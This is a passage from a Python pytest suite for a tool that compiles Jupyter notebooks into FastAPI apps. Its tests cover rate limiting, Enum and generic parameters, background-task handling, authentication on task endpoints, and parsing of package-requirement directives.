payload = {{"a": 1, "b": 2}}
headers = {{"X-API-Key": "key-a"}}

first = client.post("/add", json=payload, headers=headers)
assert first.status_code == 200, first.text
assert first.headers["X-RateLimit-Limit"] == "2", first.headers
assert first.headers["X-RateLimit-Remaining"] == "1", first.headers
assert int(first.headers["X-RateLimit-Reset"]) > 0, first.headers

second = client.post("/add", json=payload, headers=headers)
assert second.status_code == 200, second.text
assert second.headers["X-RateLimit-Remaining"] == "0", second.headers

third = client.post("/add", json=payload, headers=headers)
assert third.status_code == 429, third.text
assert third.headers["X-RateLimit-Limit"] == "2", third.headers
assert third.headers["X-RateLimit-Remaining"] == "0", third.headers
assert int(third.headers["X-RateLimit-Reset"]) > 0, third.headers

# An unauthenticated/unlimited endpoint (rate limiting only ever applies
# once a request has already authenticated via verify_api_key) gets none
# of these -- confirms they're not stamped globally on every response.
health = client.get("/health")
assert "X-RateLimit-Limit" not in health.headers, health.headers

print("RATE_LIMIT_HEADERS_E2E_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir),
        capture_output=True,
        text=True,
        timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "RATE_LIMIT_HEADERS_E2E_OK" in proc.stdout


def test_compiler_pipeline_typing_generic_and_enum_params_work_end_to_end(tmp_path):
    """Confirmed exploitable before this fix: a parameter typed with a
    typing-module generic (List[float], Optional[str], Dict[str, Any]) or
    a notebook-defined Enum produced a generated Pydantic field
    referencing a name nothing in the generated app imports. The class
    definition itself didn't fail (deferred annotation evaluation), but
    the very first real use -- building the schema for /docs, /openapi.json,
    or the first request -- raised PydanticUserError/NameError.
    """

    workdir = tmp_path / "workdir"
    workdir.mkdir()

    notebook_path = workdir / "nb.ipynb"
    notebook_path.write_text(
        json.dumps(
            {
                "nbformat": 4,
                "nbformat_minor": 5,
                "metadata": {},
                "cells": [
                    {
                        "cell_type": "code",
                        "execution_count": None,
                        "metadata": {},
                        "outputs": [],
                        "source": (
                            "from typing import List, Optional, Dict, Any\n"
                            "from enum import Enum\n\n"
                            "class Priority(Enum):\n"
                            "    LOW = 'low'\n"
                            "    HIGH = 'high'\n\n"
                            "def summarize(\n"
                            "    scores: List[float],\n"
                            "    label: Optional[str] = None,\n"
                            "    meta: Dict[str, Any] = None,\n"
                            "    priority: Optional[Priority] = None,\n"
                            ") -> str:\n"
                            "    return label or 'none'\n"
                        ),
                    }
                ],
            }
        ),
        encoding="utf-8",
    )

    script = f"""
import sys
sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app, SummarizeRequest
from fastapi.testclient import TestClient

# Building the schema is exactly what raised PydanticUserError before this fix.
schema = SummarizeRequest.model_json_schema()
assert schema["properties"]["scores"]["type"] == "array", schema

client = TestClient(app)
resp = client.post(
    "/summarize",
    json={{"scores": [1.0, 2.0], "label": "x", "meta": {{"a": 1}}}},
    headers={{"X-API-Key": "notebook-to-api-dev-key"}},
)
assert resp.status_code == 200, resp.text
assert resp.json() == {{"result": "x"}}, resp.json()
print("TYPING_GENERIC_ENUM_E2E_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir),
        capture_output=True,
        text=True,
        timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "TYPING_GENERIC_ENUM_E2E_OK" in proc.stdout


def test_compiler_pipeline_enum_default_param_is_usable_end_to_end(tmp_path):
    """Confirmed exploitable before this fix: a parameter defaulting to a
    notebook-defined Enum member (e.g. `priority: Priority = Priority.HIGH`)
    got repr()'d into the generated Pydantic model exactly like a literal
    default, silently turning it into the *string* "Priority.HIGH" instead
    of the actual enum member. A caller omitting that field to take its
    default then passed the raw string straight into the notebook's own
    function, which crashed with an AttributeError the moment it tried to
    use it as an actual Priority (e.g. `.value`).
    """

    workdir = tmp_path / "workdir"
    workdir.mkdir()

    notebook_path = workdir / "nb.ipynb"
    notebook_path.write_text(
        json.dumps(
            {
                "nbformat": 4,
                "nbformat_minor": 5,
                "metadata": {},
                "cells": [
                    {
                        "cell_type": "code",
                        "execution_count": None,
                        "metadata": {},
                        "outputs": [],
                        "source": (
                            "from enum import Enum\n\n"
                            "class Priority(Enum):\n"
                            "    LOW = 'low'\n"
                            "    HIGH = 'high'\n\n"
                            "def set_priority(priority: Priority = Priority.HIGH) -> str:\n"
                            "    return priority.value\n"
                        ),
                    }
                ],
            }
        ),
        encoding="utf-8",
    )

    script = f"""
import sys
sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

client = TestClient(app)
headers = {{"X-API-Key": "notebook-to-api-dev-key"}}

# Omitting "priority" entirely must fall back to the real Priority.HIGH
# enum member, not the string "Priority.HIGH".
default_resp = client.post("/set_priority", json={{}}, headers=headers)
assert default_resp.status_code == 200, default_resp.text
assert default_resp.json() == {{"result": "high"}}, default_resp.json()

explicit_resp = client.post(
    "/set_priority", json={{"priority": "low"}}, headers=headers
)
assert explicit_resp.status_code == 200, explicit_resp.text
assert explicit_resp.json() == {{"result": "low"}}, explicit_resp.json()

print("ENUM_DEFAULT_E2E_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir),
        capture_output=True,
        text=True,
        timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "ENUM_DEFAULT_E2E_OK" in proc.stdout


def test_compiler_pipeline_background_tasks_are_evicted_after_ttl_expires(tmp_path):
    """Confirmed exploitable before this fix: the generated TASKS registry
    never evicted anything on its own -- a long-running deployment
    handling steady background-task traffic accumulated one entry per
    call forever. With TASK_TTL_SECONDS forced to 0 (via the
    NOTEBOOK_API_TASK_TTL_SECONDS env var the generated app already
    reads), a task created before a second task must be gone by the time
    the second one is created, since eviction runs opportunistically on
    every new task's creation.
    """

    workdir = tmp_path / "workdir"
    workdir.mkdir()

    notebook_path = workdir / "nb.ipynb"
    notebook_path.write_text(
        json.dumps(
            {
                "nbformat": 4,
                "nbformat_minor": 5,
                "metadata": {},
                "cells": [
                    {
                        "cell_type": "code",
                        "execution_count": None,
                        "metadata": {},
                        "outputs": [],
                        "source": (
                            "def process_data(x: int) -> int:\n"
                            "    return x\n"
                        ),
                    }
                ],
            }
        ),
        encoding="utf-8",
    )

    script = f"""
import os
import sys
import time

os.environ["NOTEBOOK_API_TASK_TTL_SECONDS"] = "0"

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

client = TestClient(app)
headers = {{"X-API-Key": "notebook-to-api-dev-key"}}

first = client.post("/process_data", json={{"x": 1}}, headers=headers)
assert first.status_code == 200, first.text
first_task_id = first.json()["task_id"]

# Any nonzero elapsed time exceeds a TTL of 0, so the first task is
# eligible for eviction by the time the second one is created.
time.sleep(0.01)

second = client.post("/process_data", json={{"x": 2}}, headers=headers)
assert second.status_code == 200, second.text

lookup = client.get(f"/tasks/{{first_task_id}}", headers=headers)
assert lookup.status_code == 410, lookup.text
assert first_task_id in lookup.json()["detail"], lookup.json()

print("TASK_TTL_EVICTION_E2E_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir),
        capture_output=True,
        text=True,
        timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "TASK_TTL_EVICTION_E2E_OK" in proc.stdout


def test_compiler_pipeline_unknown_task_id_returns_404(tmp_path):
    """Confirmed exploitable before this fix: GET/DELETE /tasks/{task_id}
    for a task_id that was never created (or has since been evicted --
    see test_compiler_pipeline_background_tasks_are_evicted_after_ttl_expires
    above, or simply deleted by another caller) returned HTTP 200 with a
    body of {"error": "Task not found"}, instead of a 404. That's not
    just a wrong status code for its own sake: this is the exact endpoint
    the generated Python/TypeScript SDK's get_task/wait_for_task poll
    (backend/exporters/sdk_generator.py), and both rely on
    response.raise_for_status() to signal failure -- which never fires
    for a 200. wait_for_task additionally only checks whether
    task.get('status') != 'processing' to decide a task is "finished",
    so a task_id that no longer exists reads as status=None, which is
    trivially != 'processing' -- meaning wait_for_task returned
    {"error": "Task not found"} straight to the caller as if it were the
    task's actual, successful result, with no exception raised at all.
    Now a real 404 lets raise_for_status() do its job.
    """

    workdir = tmp_path / "workdir"
    workdir.mkdir()

    notebook_path = workdir / "nb.ipynb"
    notebook_path.write_text(
        json.dumps(
            {
                "nbformat": 4,
                "nbformat_minor": 5,
                "metadata": {},
                "cells": [
                    {
                        "cell_type": "code",
                        "execution_count": None,
                        "metadata": {},
                        "outputs": [],
                        "source": (
                            "def process_data(x: int) -> int:\n"
                            "    return x\n"
                        ),
                    }
                ],
            }
        ),
        encoding="utf-8",
    )

    script = f"""
import sys
sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

client = TestClient(app)
headers = {{"X-API-Key": "notebook-to-api-dev-key"}}

lookup = client.get("/tasks/does-not-exist", headers=headers)
assert lookup.status_code == 404, lookup.text
assert "does-not-exist" in lookup.json()["detail"], lookup.json()

deletion = client.delete("/tasks/does-not-exist", headers=headers)
assert deletion.status_code == 404, deletion.text
assert "does-not-exist" in deletion.json()["detail"], deletion.json()

print("UNKNOWN_TASK_ID_404_E2E_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir),
        capture_output=True,
        text=True,
        timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "UNKNOWN_TASK_ID_404_E2E_OK" in proc.stdout


def test_compiler_pipeline_background_task_with_unserializable_result_is_reported_as_failed(
    tmp_path,
):
    """Confirmed exploitable before this fix: a background function
    returning something FastAPI's own response serialization can't
    encode (e.g. a complex number -- Python builtin, no extra dependency
    needed to demonstrate this; a raw numpy array or pandas DataFrame is
    the more common real-world case for "process_data", an entirely
    ordinary thing for the 'process'/'train'/'generate'/'embed' keywords
    that route a function to a background task in the first place, but
    requires numpy as a test dependency this project doesn't otherwise
    have) marked the task "completed" with that unserializable result
    stored as-is. GET /tasks/{task_id} then crashed with an unhandled
    500 the moment FastAPI tried to serialize the response -- and so did
    GET /tasks entirely, for *every* task in the registry, not just the
    offending one, since it returns them all in a single response.
    """

    workdir = tmp_path / "workdir"
    workdir.mkdir()

    notebook_path = workdir / "nb.ipynb"
    notebook_path.write_text(
        json.dumps(
            {
                "nbformat": 4,
                "nbformat_minor": 5,
                "metadata": {},
                "cells": [
                    {
                        "cell_type": "code",
                        "execution_count": None,
                        "metadata": {},
                        "outputs": [],
                        "source": (
                            "def process_data(x: int) -> object:\n"
                            "    return object()\n"
                        ),
                    }
                ],
            }
        ),
        encoding="utf-8",
    )

    script = f"""
import sys
import time

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

client = TestClient(app)
headers = {{"X-API-Key": "notebook-to-api-dev-key"}}

submitted = client.post("/process_data", json={{"x": 5}}, headers=headers)
assert submitted.status_code == 200, submitted.text
task_id = submitted.json()["task_id"]

deadline = time.time() + 5
while True:
    lookup = client.get(f"/tasks/{{task_id}}", headers=headers)
    assert lookup.status_code == 200, lookup.text
    if lookup.json().get("status") != "processing":
        break
    assert time.time() < deadline, "task never left processing"
    time.sleep(0.01)

task = lookup.json()
assert task["status"] == "failed", task
assert "error" in task, task
assert "result" not in task, task

# GET /tasks must still succeed too -- not crash for *every* task in the
# registry just because one of them has an unserializable result.
listing = client.get("/tasks", headers=headers)
assert listing.status_code == 200, listing.text
assert listing.json()["tasks"][task_id]["status"] == "failed"

print("UNSERIALIZABLE_RESULT_E2E_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir),
        capture_output=True,
        text=True,
        timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "UNSERIALIZABLE_RESULT_E2E_OK" in proc.stdout


def test_compiler_pipeline_background_task_result_is_run_through_jsonable_encoder(
    tmp_path,
):
    """A JSON-safe result (unlike the numpy case above) must still be
    delivered correctly -- and jsonable_encoder should actually convert a
    type json.dumps alone can't handle natively (a datetime) into a
    JSON-safe value, rather than merely happening not to break on it.
    """

    workdir = tmp_path / "workdir"
    workdir.mkdir()

    notebook_path = workdir / "nb.ipynb"
    notebook_path.write_text(
        json.dumps(
            {
                "nbformat": 4,
                "nbformat_minor": 5,
                "metadata": {},
                "cells": [
                    {
                        "cell_type": "code",
                        "execution_count": None,
                        "metadata": {},
                        "outputs": [],
                        "source": (
                            "import datetime\n\n"
                            "def generate_report(year: int) -> dict:\n"
                            "    return {\n"
                            "        'year': year,\n"
                            "        'generated_on': datetime.date(2024, 1, 1),\n"
                            "    }\n"
                        ),
                    }
                ],
            }
        ),
        encoding="utf-8",
    )

    script = f"""
import sys
import time

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

client = TestClient(app)
headers = {{"X-API-Key": "notebook-to-api-dev-key"}}

submitted = client.post("/generate_report", json={{"year": 2024}}, headers=headers)
assert submitted.status_code == 200, submitted.text
task_id = submitted.json()["task_id"]

deadline = time.time() + 5
while True:
    lookup = client.get(f"/tasks/{{task_id}}", headers=headers)
    assert lookup.status_code == 200, lookup.text
    if lookup.json().get("status") != "processing":
        break
    assert time.time() < deadline, "task never left processing"
    time.sleep(0.01)

task = lookup.json()
assert task["status"] == "completed", task
assert task["result"] == {{"year": 2024, "generated_on": "2024-01-01"}}, task

print("JSONABLE_ENCODER_RESULT_E2E_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir),
        capture_output=True,
        text=True,
        timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "JSONABLE_ENCODER_RESULT_E2E_OK" in proc.stdout


def _free_tcp_port():
    with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as sock:
        sock.bind(("127.0.0.1", 0))
        return sock.getsockname()[1]


def _wait_until_serving(base_url, deadline):
    while time.time() < deadline:
        try:
            with urllib.request.urlopen(f"{base_url}/health", timeout=1):
                return
        except (urllib.error.URLError, ConnectionError):
            time.sleep(0.05)
    raise TimeoutError(f"Server at {base_url} never became ready")


def test_compiler_pipeline_background_task_does_not_block_the_event_loop(tmp_path):
    """Confirmed exploitable before this fix: _run_background_task called
    a synchronous notebook function directly, which ran its entire body
    inline on this app's single asyncio event loop -- the exact same loop
    every other request, including a completely unrelated GET /health,
    is served from. Confirmed against a real (non-TestClient) uvicorn
    server: a background task doing nothing but time.sleep(1) froze a
    concurrent GET /health for the full second, the opposite of what
    "background" is supposed to mean -- and especially damaging since the
    "train"/"process"/"generate"/"embed"/"scrape" keywords that route a
    function to a background task in the first place are routinely slow,
    CPU-bound work, not quick one-liners.

    Runs a real uvicorn subprocess (TestClient's in-process request
    handling doesn't reliably reproduce this class of event-loop-blocking
    bug) and measures how long a concurrent GET /health actually takes
    while a slow background task is in flight.
    """

    workdir = tmp_path / "workdir"
    workdir.mkdir()

    notebook_path = workdir / "nb.ipynb"
    notebook_path.write_text(
        json.dumps(
            {
                "nbformat": 4,
                "nbformat_minor": 5,
                "metadata": {},
                "cells": [
                    {
                        "cell_type": "code",
                        "execution_count": None,
                        "metadata": {},
                        "outputs": [],
                        "source": (
                            "import time\n\n"
                            "def train_slow(x: int) -> int:\n"
                            "    time.sleep(1)\n"
                            "    return x\n"
                        ),
                    }
                ],
            }
        ),
        encoding="utf-8",
    )

    from backend.compiler import compile_notebook

    compile_notebook(str(notebook_path), str(workdir / "generated"))

    port = _free_tcp_port()
    base_url = f"http://127.0.0.1:{port}"

    env = dict(os.environ)
    env["PYTHONPATH"] = f"{PROJECT_ROOT}{os.pathsep}{workdir}{os.pathsep}{env.get('PYTHONPATH', '')}"

    server = subprocess.Popen(
        [
            sys.executable, "-m", "uvicorn", "generated.app:app",
            "--host", "127.0.0.1", "--port", str(port),
        ],
        cwd=str(workdir),
        env=env,
        stdout=subprocess.DEVNULL,
        stderr=subprocess.DEVNULL,
    )

    try:
        _wait_until_serving(base_url, time.time() + 20)

        headers = {"X-API-Key": "notebook-to-api-dev-key", "Content-Type": "application/json"}
        submit_req = urllib.request.Request(
            f"{base_url}/train_slow", data=b'{"x": 5}', headers=headers, method="POST"
        )
        with urllib.request.urlopen(submit_req, timeout=5) as resp:
            task_id = json.loads(resp.read())["task_id"]

        # The background task is now "processing" (it sleeps for a full
        # second). A concurrent, completely unrelated request must not be
        # stuck waiting behind it -- generously bounded well under the
        # task's own 1s sleep to leave room for scheduling jitter, while
        # still being a strong signal against the ~1s this took before
        # this fix.
        start = time.monotonic()
        with urllib.request.urlopen(f"{base_url}/health", timeout=5):
            pass
        elapsed = time.monotonic() - start

        assert elapsed < 0.5, (
            f"GET /health took {elapsed:.3f}s while a background task was "
            "running -- the event loop is still being blocked"
        )

        # The task itself must still actually complete with the right
        # result, not just "not block anything else".
        deadline = time.time() + 10
        while True:
            with urllib.request.urlopen(
                urllib.request.Request(f"{base_url}/tasks/{task_id}", headers=headers),
                timeout=5,
            ) as resp:
                task = json.loads(resp.read())
            if task["status"] != "processing":
                break
            assert time.time() < deadline, "task never left processing"
            time.sleep(0.05)

        assert task == {
            "status": "completed",
            "result": 5,
            "created_at": task["created_at"],
            "started_at": task["started_at"],
            "finished_at": task["finished_at"],
            "callback_url": None,
            "request_id": task["request_id"],
            "endpoint": "/train_slow",
            "expires_at": task["expires_at"],
            "progress": {"fraction": 1.0, "message": None, "updated_at": task["progress"]["updated_at"]},  # a finished task is complete
        }
        assert task["request_id"]
        assert task["created_at"] <= task["started_at"] <= task["finished_at"]

    finally:
        server.terminate()
        try:
            server.wait(timeout=5)
        except subprocess.TimeoutExpired:
            server.kill()
            server.wait(timeout=5)


def test_compiler_pipeline_background_endpoint_rejects_tasks_past_the_configured_limit(
    tmp_path,
):
    """Confirmed exploitable before this fix: _evict_expired_tasks only
    bounds TASKS' *long-term* growth (nothing older than
    TASK_TTL_SECONDS survives) -- a burst of requests arriving faster
    than that TTL still grew TASKS without any limit in the meantime.
    With NOTEBOOK_API_MAX_TASKS forced to 2, a third concurrent
    background request must be refused with 503 instead of silently
    accepted.
    """

    workdir = tmp_path / "workdir"
    workdir.mkdir()

    notebook_path = workdir / "nb.ipynb"
    notebook_path.write_text(
        json.dumps(
            {
                "nbformat": 4,
                "nbformat_minor": 5,
                "metadata": {},
                "cells": [
                    {
                        "cell_type": "code",
                        "execution_count": None,
                        "metadata": {},
                        "outputs": [],
                        "source": (
                            "def train_model(epochs: int) -> str:\n"
                            "    return 'done'\n"
                        ),
                    }
                ],
            }
        ),
        encoding="utf-8",
    )

    script = f"""
import os
import sys

os.environ["NOTEBOOK_API_MAX_TASKS"] = "2"

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

client = TestClient(app)
headers = {{"X-API-Key": "notebook-to-api-dev-key"}}

first = client.post("/train_model", json={{"epochs": 1}}, headers=headers)
assert first.status_code == 200, first.text

second = client.post("/train_model", json={{"epochs": 1}}, headers=headers)
assert second.status_code == 200, second.text

third = client.post("/train_model", json={{"epochs": 1}}, headers=headers)
assert third.status_code == 503, third.text
assert "Too many pending background tasks" in third.text, third.text

print("MAX_PENDING_TASKS_E2E_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir),
        capture_output=True,
        text=True,
        timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "MAX_PENDING_TASKS_E2E_OK" in proc.stdout


def test_compiler_pipeline_tasks_endpoints_reject_unauthenticated_requests(tmp_path):
    """Confirmed exploitable before this fix: GET /tasks and GET
    /tasks/{task_id} returned stored function call inputs/outputs with no
    API key at all, and the DELETE/POST tasks endpoints let anyone wipe
    task state -- every other endpoint in the generated app (including
    /auth/validate) required Depends(verify_api_key), but the entire
    /tasks family was left open.
    """

    notebook = nbformat.v4.new_notebook()

    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "def process_data(x: int) -> int:\n"
            "    return x\n"
        )
    )

    notebook_path = tmp_path / "tasksauth.ipynb"

    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    output_dir = tmp_path / "generated"

    compile_notebook(str(notebook_path), str(output_dir))

    script = f"""
import sys
sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(output_dir.parent)!r})

from generated.app import app
from fastapi.testclient import TestClient

client = TestClient(app)

assert client.get("/tasks").status_code == 401
assert client.get("/tasks/whatever").status_code == 401
assert client.delete("/tasks/completed").status_code == 401
assert client.delete("/tasks/failed").status_code == 401
assert client.post("/tasks/cleanup").status_code == 401
assert client.post("/tasks/reset").status_code == 401
assert client.delete("/tasks/whatever").status_code == 401

headers = {{"X-API-Key": "notebook-to-api-dev-key"}}
assert client.get("/tasks", headers=headers).status_code == 200
assert client.post("/tasks/reset", headers=headers).status_code == 200

print("TASKS_AUTH_E2E_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(output_dir.parent),
        capture_output=True,
        text=True,
        timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "TASKS_AUTH_E2E_OK" in proc.stdout

def test_extract_explicit_requirements_finds_a_directive_in_a_cell():

    code_cells = [
        "# notebook-to-api: requires opencv-python-headless==4.9.0.80\n"
        "import pandas\n"
    ]

    assert _extract_explicit_requirements(code_cells) == [
        "opencv-python-headless==4.9.0.80"
    ]


def test_extract_explicit_requirements_finds_a_directive_indented_inside_a_function():

    code_cells = [
        "def f() -> int:\n"
        "    # notebook-to-api: requires extra-runtime-only-pkg==2.0\n"
        "    return 1\n"
    ]

    assert _extract_explicit_requirements(code_cells) == [
        "extra-runtime-only-pkg==2.0"
    ]


def test_extract_explicit_requirements_supports_a_vcs_or_extras_spec():

    code_cells = [
        "# notebook-to-api: requires my-private-pkg @ git+https://example.com/pkg.git\n"
        "# notebook-to-api: requires somepkg[extra]==1.2.3\n"
    ]

    specs = _extract_explicit_requirements(code_cells)

    assert "my-private-pkg @ git+https://example.com/pkg.git" in specs
    assert "somepkg[extra]==1.2.3" in specs


def test_extract_explicit_requirements_deduplicates_exact_matches_across_cells():

    code_cells = [
        "# notebook-to-api: requires somepkg==1.0\n",
        "# notebook-to-api: requires somepkg==1.0\n",
    ]

    assert _extract_explicit_requirements(code_cells) == ["somepkg==1.0"]


def test_extract_explicit_requirements_ignores_an_unrelated_comment():

    code_cells = [
        "# this notebook-to-api project requires careful review\n"
        "import pandas\n"
    ]

    assert _extract_explicit_requirements(code_cells) == []


def test_extract_explicit_requirements_returns_an_empty_list_with_no_directives():

    code_cells = ["import pandas\n\ndef f() -> int:\n    return 1\n"]

    assert _extract_explicit_requirements(code_cells) == []


def test_extract_explicit_requirements_ignores_a_directive_inside_a_docstring():
    """Confirmed exploitable before this fix: a notebook author
    documenting this tool's own directive syntax inside a function's
    docstring -- an entirely ordinary way to explain a convention to
    teammates -- silently activated a real "requires" directive, adding
    a bogus requirements.txt line for a package that was never actually
    needed.
    """

    code_cells = [
        "def compute(x):\n"
        '    """\n'
        "    Notebook convention docs:\n"
        "    # notebook-to-api: requires some-fake-package==1.0\n"
        "    (just documenting the syntax here, not actually needed)\n"
        '    """\n'
        "    return x\n"
    ]

    assert _extract_explicit_requirements(code_cells) == []


def test_extract_explicit_requirements_still_finds_a_directive_right_after_a_docstring():

    code_cells = [
        "def compute(x):\n"
        '    """A normal docstring."""\n'
        "    # notebook-to-api: requires real-package==2.0\n"
        "    return x\n"
    ]

    assert _extract_explicit_requirements(code_cells) == ["real-package==2.0"]


def test_extract_explicit_apt_packages_finds_a_directive_in_a_cell():

    code_cells = [
        "# notebook-to-api: apt-requires libpq-dev\n"
        "import psycopg2\n"
    ]

    assert _extract_explicit_apt_packages(code_cells) == ["libpq-dev"]


def test_extract_explicit_apt_packages_finds_a_directive_indented_inside_a_function():

    code_cells = [
        "def f() -> int:\n"
        "    # notebook-to-api: apt-requires libgl1\n"
        "    return 1\n"
    ]

    assert _extract_explicit_apt_packages(code_cells) == ["libgl1"]


def test_extract_explicit_apt_packages_supports_a_version_pin():

    code_cells = [
        "# notebook-to-api: apt-requires libpq-dev=13.11-0+deb12u1\n"
    ]

    assert _extract_explicit_apt_packages(code_cells) == [
        "libpq-dev=13.11-0+deb12u1"
    ]


def test_extract_explicit_apt_packages_deduplicates_exact_matches_across_cells():

    code_cells = [
        "# notebook-to-api: apt-requires libpq-dev\n",
        "# notebook-to-api: apt-requires libpq-dev\n",
    ]

    assert _extract_explicit_apt_packages(code_cells) == ["libpq-dev"]


def test_extract_explicit_apt_packages_preserves_first_seen_order_across_cells():

    code_cells = [
        "# notebook-to-api: apt-requires libpq-dev\n",
        "# notebook-to-api: apt-requires libgl1\n",
    ]

    assert _extract_explicit_apt_packages(code_cells) == ["libpq-dev", "libgl1"]


def test_extract_explicit_apt_packages_allows_two_different_pins_for_the_same_package():
    """Unlike _extract_explicit_requirements' own "requires" directive,
    apt-get itself doesn't hard-fail on two mentions of the same package
    -- it simply installs whichever comes last -- so there is no
    equivalent conflict to raise for here.
    """

    code_cells = [
        "# notebook-to-api: apt-requires libpq-dev=1.0\n"
        "# notebook-to-api: apt-requires libpq-dev=2.0\n"
    ]

    assert _extract_explicit_apt_packages(code_cells) == [
        "libpq-dev=1.0", "libpq-dev=2.0",
    ]


def test_extract_explicit_apt_packages_ignores_an_unrelated_comment():

    code_cells = [
        "# this notebook-to-api project requires careful review\n"
        "import pandas\n"
    ]

    assert _extract_explicit_apt_packages(code_cells) == []


def test_extract_explicit_apt_packages_does_not_match_the_requires_directive():

    code_cells = [
        "# notebook-to-api: requires psycopg2==2.9.9\n"
    ]

    assert _extract_explicit_apt_packages(code_cells) == []


def test_extract_explicit_apt_packages_returns_an_empty_list_with_no_directives():

    code_cells = ["import pandas\n\ndef f() -> int:\n    return 1\n"]

    assert _extract_explicit_apt_packages(code_cells) == []


def test_extract_explicit_apt_packages_ignores_a_directive_inside_a_docstring():

    code_cells = [
        "def compute(x):\n"
        '    """\n'
        "    # notebook-to-api: apt-requires curl\n"
        '    """\n'
        "    return x\n"
    ]

    assert _extract_explicit_apt_packages(code_cells) == []


def test_extract_explicit_requirements_raises_for_conflicting_specs_in_the_same_cell():
    """Two different specs for the same package both surviving into
    requirements.txt is the identical "Double requirement given" pip
    failure resolve_requirements' own docstring already describes fixing
    for the auto-detected-vs-explicit case (see
    test_resolve_requirements_drops_the_auto_detected_line_that_conflicts_with_an_explicit_one
    below) -- just for two explicit directives naming the same package
    instead, e.g. left behind after pinning a different version while
    iterating on a notebook.
    """

    code_cells = [
        "# notebook-to-api: requires numpy==1.24.0\n"
        "# notebook-to-api: requires numpy==1.26.0\n"
    ]

    with pytest.raises(ValueError, match="numpy"):
        _extract_explicit_requirements(code_cells)


def test_extract_explicit_requirements_raises_for_conflicting_specs_across_cells():

    code_cells = [
        "# notebook-to-api: requires numpy==1.24.0\nimport pandas\n",
        "def f() -> int:\n    return 1\n",
        "# notebook-to-api: requires numpy==1.26.0\n",
    ]

    with pytest.raises(ValueError, match="numpy"):
        _extract_explicit_requirements(code_cells)


def test_extract_explicit_requirements_conflict_detection_is_case_insensitive():
    """PyPI distribution names are themselves case-insensitive -- pip
    normalizes "NumPy"/"numpy"/"nUmPy" to the identical project -- so a
    directive spelled differently than another must still be recognized
    as naming the same package.
    """

    code_cells = [
        "# notebook-to-api: requires NumPy==1.24.0\n"
        "# notebook-to-api: requires numpy==1.26.0\n"
    ]

    with pytest.raises(ValueError, match="(?i)numpy"):
        _extract_explicit_requirements(code_cells)


def test_extract_explicit_requirements_conflict_detection_normalizes_separators():
    """PyPI normalizes "-"/"_"/"." runs in a project name to a single "-"
    (PEP 503), not just case -- "python-dateutil" and "python_dateutil"
    are the identical distribution to pip, so two directives spelled with
    different separators for the same package must still be recognized
    as conflicting, the identical "Double requirement given" pip failure
    this check already exists to catch for the case-only variant above.
    """

    code_cells = [
        "# notebook-to-api: requires python-dateutil==2.8.0\n"
        "# notebook-to-api: requires python_dateutil==2.9.0\n"
    ]

    with pytest.raises(ValueError, match="(?i)python.dateutil"):
        _extract_explicit_requirements(code_cells)


def test_extract_explicit_requirements_error_names_both_conflicting_specs():

    code_cells = [
        "# notebook-to-api: requires numpy==1.24.0\n"
        "# notebook-to-api: requires numpy==1.26.0\n"
    ]

    with pytest.raises(ValueError) as exc_info:
        _extract_explicit_requirements(code_cells)

    message = str(exc_info.value)
    assert "numpy==1.24.0" in message
    assert "numpy==1.26.0" in message


def test_extract_explicit_requirements_allows_identical_specs_repeated():
    """An exact-duplicate line is not a conflict -- exact-duplicate
    removal (test_extract_explicit_requirements_deduplicates_exact_matches_across_cells
    above) already handles this case cleanly, and must keep doing so
    with conflict detection layered on top of it.
    """

    code_cells = [
        "# notebook-to-api: requires somepkg==1.0\n",
        "# notebook-to-api: requires somepkg==1.0\n",
    ]

